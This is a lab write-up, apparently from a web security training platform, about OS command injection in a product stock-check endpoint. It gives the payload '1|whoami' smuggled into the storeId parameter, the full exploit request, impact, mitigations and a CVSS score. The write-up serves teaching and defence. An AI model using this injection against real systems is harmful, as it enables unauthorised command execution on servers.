# Title: OS Command Injection in Stock Check Feature (Simple Case)

## Description
The application is vulnerable to OS Command Injection in the product stock-checking functionality. The `storeId` (and `productId`) parameters submitted to the `/product/stock` endpoint are passed directly to an operating system command (a shell call to a stock-checking utility) without sanitization.

The backend executes a command similar to:

```bash
stockreport.pl <productId> <storeId>
```

By injecting shell metacharacters into one of the parameters, an attacker can append arbitrary operating system commands, which are executed with the privileges of the web application.

## Steps to Exploit
1. Navigate to a product page and use the "Check stock" feature.
2. Intercept the resulting `POST /product/stock` request in Burp Suite.
3. Locate the `storeId` parameter.
4. Replace its value with an injected command, e.g. `1|whoami`.
5. Forward the request.
6. Observe that the HTTP response contains the output of the `whoami` command (e.g., `peter-XXXXXX`).

## Proof of Concept

**Payload (storeId parameter):**
```
1|whoami
```

**Request:**
```
POST /product/stock HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

productId=1&storeId=1|whoami
```

**Original Command:**
```bash
stockreport.pl 1 1
```

**Modified Command:**
```bash
stockreport.pl 1 1 | whoami
```

The pipe character (`|`) chains the injected `whoami` command. Its output is reflected back in the application response, confirming arbitrary command execution.

![2101](images/2101.png)

![2102](images/2102.png)

## Impact
- Arbitrary command execution on the underlying server (Remote Code Execution).
- Full compromise of the host operating system in the context of the web application.
- Exfiltration of sensitive files, credentials, and source code.
- Lateral movement and potential pivot into internal infrastructure.
- Complete loss of confidentiality, integrity, and availability.

## Mitigation / Remediation
1. Avoid calling OS commands from application code wherever possible; use native library APIs instead.
2. If OS commands are unavoidable, use parameterized command execution APIs that separate the command from its arguments (no shell interpretation).
3. Implement strict allow-list input validation (e.g., numeric-only `storeId`/`productId`).
4. Run the application with the least privileges necessary.
5. Escape shell metacharacters as a defense-in-depth measure.

## CVSS Score
**CVSS v3.1 Score: 9.8 (Critical)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via an HTTP request.
- **Attack Complexity: Low** — A single metacharacter payload achieves execution.
- **Privileges Required: None** — No authentication required.
- **User Interaction: None** — No user action required.
- **Scope: Unchanged** — Execution occurs within the application's host context.
- **Confidentiality Impact: High** — Arbitrary file/credential disclosure.
- **Integrity Impact: High** — Attacker can modify files and system state.
- **Availability Impact: High** — Attacker can disrupt or destroy the host.
